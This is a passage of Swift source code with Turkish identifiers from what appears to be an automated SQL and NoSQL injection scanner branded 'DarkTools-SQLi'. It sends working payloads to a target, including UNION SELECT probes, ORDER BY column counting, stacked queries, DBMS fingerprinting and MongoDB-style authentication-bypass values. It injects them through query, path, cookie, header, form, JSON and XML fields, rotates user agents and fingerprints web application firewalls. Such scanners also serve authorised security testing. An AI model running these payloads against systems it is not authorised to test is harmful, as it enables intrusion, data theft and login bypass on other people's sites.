            if let sutunSayisi = await orderBySutunSayisiBul(istekUret: istekUret, gonder: gonder, taban: taban) {
                let nullListesi = Array(repeating: "NULL", count: sutunSayisi).joined(separator: ",")
                let payload = "' UNION SELECT \(nullListesi)-- -"
                if let istek = istekUret(nokta.orijinalDeger + payload), let sonuc = await gonder(istek),
                   hataImzasiVarMi(sonuc.govde) == nil, sonuc.durumKodu == 200, taban.govde != sonuc.govde {
                    var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                         tip: "UNION-based SQL Injection (ORDER BY ile doğrulandı)",
                                         detay: "ORDER BY ile tespit edilen sütun sayısı: \(sutunSayisi)",
                                         risk: "Yüksek", dbms: nil, payload: payload)
                    b.nokta = nokta
                    return b
                }
            }

            // ORDER BY sonuç vermezse eski kör UNION denemesine geri dön (yedek yöntem)
            for sutunSayisi in 1...6 {
                if Task.isCancelled { return nil }
                let nullListesi = Array(repeating: "NULL", count: sutunSayisi).joined(separator: ",")
                let payload = "' UNION SELECT \(nullListesi)-- -"
                guard let istek = istekUret(nokta.orijinalDeger + payload) else { continue }
                guard let sonuc = await gonder(istek) else { continue }
                guard hataImzasiVarMi(sonuc.govde) == nil, sonuc.durumKodu == 200 else { continue }
                if taban.govde != sonuc.govde {
                    var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                         tip: "Olası UNION-based SQL Injection",
                                         detay: "Sütun sayısı uyumu: \(sutunSayisi), hata vermeden yanıt değişti",
                                         risk: "Orta", dbms: nil, payload: payload)
                    b.nokta = nokta
                    return b
                }
            }
        }

        guard yapilandirma.siddet == .agresif else { return nil }

        if let taban {
            let stackedPayload = "'; SELECT 1-- -"
            if let istek = istekUret(nokta.orijinalDeger + stackedPayload),
               let sonuc = await gonder(istek),
               sonuc.durumKodu == 200, sonuc.govde != taban.govde, hataImzasiVarMi(sonuc.govde) == nil {
                var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                     tip: "Olası Stacked Queries desteği",
                                     detay: "İkinci ifade hata vermeden işlendi gibi görünüyor",
                                     risk: "Orta", dbms: nil, payload: stackedPayload)
                b.nokta = nokta
                return b
            }

            for aday in dbmsFingerprintPayloadlari {
                if Task.isCancelled { return nil }
                guard let istek = istekUret(nokta.orijinalDeger + aday.payload),
                      let sonuc = await gonder(istek) else { continue }
                if sonuc.durumKodu == 200 && sonuc.govde == taban.govde {
                    var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                         tip: "DBMS Fingerprint (olası)",
                                         detay: "\(aday.dbms) söz dizimi hata vermeden kabul edildi",
                                         risk: "Düşük", dbms: aday.dbms, payload: aday.payload)
                    b.nokta = nokta
                    return b
                }
            }
        }

        if nokta.tur == .json {
            if var bulgu = await noSqlTestEt(nokta: nokta, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma) {
                bulgu.nokta = nokta
                return bulgu
            }
        }

        return nil
    }

    /// ORDER BY N-- ile artan sırayla dener; hata imzası veya HTTP 500 görülen ilk N'den
    /// bir öncekini sütun sayısı olarak döndürür. Bulamazsa nil döner (eski yöntem devreye girer).
    private func orderBySutunSayisiBul(istekUret: (String) -> URLRequest?,
                                        gonder: (URLRequest?) async -> (govde: String, durumKodu: Int)?,
                                        taban: (govde: String, durumKodu: Int)) async -> Int? {
        var oncekiBasarili = 0
        for n in 1...10 {
            if Task.isCancelled { return nil }
            guard let istek = istekUret("1' ORDER BY \(n)-- -") else { return nil }
            guard let sonuc = await gonder(istek) else { return nil }
            let hataliMi = hataImzasiVarMi(sonuc.govde) != nil || sonuc.durumKodu == 500
            if hataliMi {
                return oncekiBasarili > 0 ? oncekiBasarili : nil
            }
            oncekiBasarili = n
        }
        return nil
    }

    // MARK: - NoSQL injection testi (JSON alanları için)

    private func noSqlTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                              yapilandirma: SQLiHedefYapilandirma) async -> SQLiFinding? {
        guard !yapilandirma.jsonGovdesi.isEmpty else { return nil }
        guard let tabanIstek = istekUretVeDoldur(nokta: nokta, yeniDeger: nokta.orijinalDeger,
                                                  temelBilesenler: temelBilesenler, yapilandirma: yapilandirma),
              let taban = await istekGonderDetayli(tabanIstek, yapilandirma: yapilandirma) else { return nil }

        for aday in noSqlPayloadlari {
            if Task.isCancelled { return nil }
            guard let govde = jsonAlaniNoSqlDegeriyleGuncelle(yapilandirma.jsonGovdesi, anahtar: nokta.ad, deger: aday.deger) else { continue }
            var yeniYapilandirma = yapilandirma
            yeniYapilandirma.jsonGovdesi = govde
            guard let istek = istekUretVeDoldur(nokta: nokta, yeniDeger: nokta.orijinalDeger,
                                                 temelBilesenler: temelBilesenler, yapilandirma: yeniYapilandirma) else { continue }
            guard let sonuc = await istekGonderDetayli(istek, yapilandirma: yeniYapilandirma) else { continue }
            durumKoduIzle(sonuc.durumKodu)

            let tabanBasarisiz = taban.durumKodu == 401 || taban.durumKodu == 403 || taban.durumKodu >= 400
            if tabanBasarisiz && sonuc.durumKodu == 200 {
                return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                    tip: "Olası NoSQL Injection (kimlik doğrulama atlatma)",
                                    detay: "Taban istek HTTP \(taban.durumKodu) döndü, \(aday.ad) payload'ı HTTP 200 aldı",
                                    risk: "Yüksek", dbms: "NoSQL (MongoDB tarzı)", payload: aday.ad)
            }
        }
        return nil
    }

    private func jsonAlaniNoSqlDegeriyleGuncelle(_ govde: String, anahtar: String, deger: Any) -> String? {
        guard let veri = govde.data(using: .utf8),
              var nesne = try? JSONSerialization.jsonObject(with: veri) as? [String: Any] else { return nil }
        nesne[anahtar] = deger
        guard JSONSerialization.isValidJSONObject(nesne),
              let yeniVeri = try? JSONSerialization.data(withJSONObject: nesne),
              let yeniMetin = String(data: yeniVeri, encoding: .utf8) else { return nil }
        return yeniMetin
    }

    // MARK: - İstek oluşturma

    private func istekUretVeDoldur(nokta: SQLiEnjeksiyonNoktasi, yeniDeger: String,
                                    temelBilesenler: URLComponents, yapilandirma: SQLiHedefYapilandirma) -> URLRequest? {
        var bilesenler = temelBilesenler
        var postAlanlari = yapilandirma.postAlanlari
        var cookieler = yapilandirma.cookieler
        var basliklar = yapilandirma.ekBasliklar
        var multipartAlanlari = yapilandirma.multipartAlanlari
        var jsonGovdesi = yapilandirma.jsonGovdesi
        var xmlGovdesi = yapilandirma.xmlGovdesi

        switch nokta.tur {
        case .get:
            bilesenler.queryItems = bilesenler.queryItems?.map { oge in
                oge.name == nokta.ad ? URLQueryItem(name: oge.name, value: yeniDeger) : oge
            }
        case .path:
            var parcalar = bilesenler.path.split(separator: "/").map(String.init)
            let temizAd = nokta.ad.replacingOccurrences(of: "yol[", with: "").replacingOccurrences(of: "]", with: "")
            if let index = Int(temizAd), index < parcalar.count {
                parcalar[index] = yeniDeger
            }
            bilesenler.path = "/" + parcalar.joined(separator: "/")
        case .post:
            postAlanlari[nokta.ad] = yeniDeger
        case .cookie:
            cookieler[nokta.ad] = yeniDeger
        case .header:
            basliklar[nokta.ad] = yeniDeger
        case .multipart:
            multipartAlanlari[nokta.ad] = yeniDeger
        case .json:
            jsonGovdesi = jsonAlaniGuncelle(jsonGovdesi, anahtar: nokta.ad, yeniDeger: yeniDeger)
        case .xml:
            xmlGovdesi = xmlAlaniGuncelle(xmlGovdesi, etiket: nokta.ad, yeniDeger: yeniDeger)
        }

        guard let url = bilesenler.url else { return nil }
        var istek = URLRequest(url: url)
        istek.timeoutInterval = 10
        istek.setValue(kullaniciAjanlari.randomElement() ?? "DarkTools-SQLi/2.3", forHTTPHeaderField: "User-Agent")

        for (ad, deger) in basliklar { istek.setValue(deger, forHTTPHeaderField: ad) }

        if !cookieler.isEmpty {
            let cookieMetni = cookieler.map { "\($0.key)=\($0.value)" }.joined(separator: "; ")
            istek.setValue(cookieMetni, forHTTPHeaderField: "Cookie")
        }

        switch nokta.tur {
        case .json:
            istek.httpMethod = "POST"
            istek.setValue("application/json", forHTTPHeaderField: "Content-Type")
            istek.httpBody = jsonGovdesi.data(using: .utf8)
        case .xml:
            istek.httpMethod = "POST"
            istek.setValue("application/xml", forHTTPHeaderField: "Content-Type")
            istek.httpBody = xmlGovdesi.data(using: .utf8)
        case .multipart:
            istek.httpMethod = "POST"
            let sinir = "DarkToolsSinir\(UUID().uuidString.prefix(8))"
            istek.setValue("multipart/form-data; boundary=\(sinir)", forHTTPHeaderField: "Content-Type")
            istek.httpBody = multipartGovdeOlustur(alanlar: multipartAlanlari, sinir: String(sinir))
        case .post:
            istek.httpMethod = "POST"
            istek.setValue("application/x-www-form-urlencoded", forHTTPHeaderField: "Content-Type")
            istek.httpBody = postAlanlari.map { "\($0.key)=\($0.value.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? "")" }.joined(separator: "&").data(using: .utf8)
        case .get, .path, .cookie, .header:
            istek.httpMethod = yapilandirma.yontem
        }

        return istek
    }

    private func jsonAlaniGuncelle(_ govde: String, anahtar: String, yeniDeger: String) -> String {
        guard let veri = govde.data(using: .utf8),
              var nesne = try? JSONSerialization.jsonObject(with: veri) as? [String: Any] else { return govde }
        nesne[anahtar] = yeniDeger
        guard let yeniVeri = try? JSONSerialization.data(withJSONObject: nesne),
              let yeniMetin = String(data: yeniVeri, encoding: .utf8) else { return govde }
        return yeniMetin
    }

    private func xmlAlaniGuncelle(_ govde: String, etiket: String, yeniDeger: String) -> String {
        let desen = "<\(etiket)>[^<]*</\(etiket)>"
        guard let regex = try? NSRegularExpression(pattern: desen) else { return govde }
        let aralik = NSRange(govde.startIndex..., in: govde)
        return regex.stringByReplacingMatches(in: govde, range: aralik, withTemplate: "<\(etiket)>\(yeniDeger)</\(etiket)>")
    }

    private func multipartGovdeOlustur(alanlar: [String: String], sinir: String) -> Data {
        var govde = Data()
        for (ad, deger) in alanlar {
            govde.append("--\(sinir)\r\n".data(using: .utf8)!)
            govde.append("Content-Disposition: form-data; name=\"\(ad)\"\r\n\r\n".data(using: .utf8)!)
            govde.append("\(deger)\r\n".data(using: .utf8)!)
        }
        govde.append("--\(sinir)--\r\n".data(using: .utf8)!)
        return govde
    }

    // MARK: - Ağ yardımcıları

    private func istekGonderDetayli(_ istek: URLRequest?, yapilandirma: SQLiHedefYapilandirma,
                                     denemeSayisi: Int = 1) async -> (govde: String, durumKodu: Int, basliklar: [String: String])? {
        guard let istek else { return nil }
        guard let oturum = secilenOturum(yapilandirma.proxy) else { return nil }

        for deneme in 0..<max(1, denemeSayisi) {
            do {
                let (veri, yanit) = try await oturum.data(for: istek)
                guard let httpYanit = yanit as? HTTPURLResponse else { return nil }
                let sinirliVeri = veri.count > azamiGovdeBayt ? veri.prefix(azamiGovdeBayt) : veri
                let govdeMetni = String(data: sinirliVeri, encoding: .utf8) ?? ""
                var basliklar: [String: String] = [:]
                for (anahtar, deger) in httpYanit.allHeaderFields {
                    if let a = anahtar as? String, let d = deger as? String { basliklar[a] = d }
                }
                return (govdeMetni, httpYanit.statusCode, basliklar)
            } catch {
                if deneme < denemeSayisi - 1 {
                    try? await Task.sleep(nanoseconds: 400_000_000)
                }
            }
        }
        return nil
    }

    private func yanitSuresi(_ istek: URLRequest?, yapilandirma: SQLiHedefYapilandirma) async -> TimeInterval? {
        guard let istek else { return nil }
        guard let oturum = secilenOturum(yapilandirma.proxy) else { return nil }
        let basla = Date()
        guard (try? await oturum.data(for: istek)) != nil else { return nil }
        return Date().timeIntervalSince(basla)
    }

    private func hataImzasiVarMi(_ govde: String) -> (imza: String, dbms: String)? {
        let kucuk = govde.lowercased()
        for (desen, dbms) in hataImzalari {
            if kucuk.contains(desen) { return (desen, dbms) }
        }
        return nil
    }

    private func wafImzasiVarMi(basliklar: [String: String], govde: String) -> String? {
        let kucukBasliklar = basliklar.reduce(into: [String: String]()) { $0[$1.key.lowercased()] = $1.value.lowercased() }
        if let sunucu = kucukBasliklar["server"] {
            if sunucu.contains("cloudflare") { return "Cloudflare" }
            if sunucu.contains("sucuri") { return "Sucuri" }
        }
        if kucukBasliklar["cf-ray"] != nil { return "Cloudflare" }
        if kucukBasliklar["x-sucuri-id"] != nil { return "Sucuri" }
        if kucukBasliklar["x-akamai-transformed"] != nil { return "Akamai" }
        let kucukGovde = govde.lowercased()
        if kucukGovde.contains("incapsula") { return "Imperva Incapsula" }
        if kucukGovde.contains("access denied") && kucukGovde.contains("mod_security") { return "ModSecurity" }
        return nil
    }
}
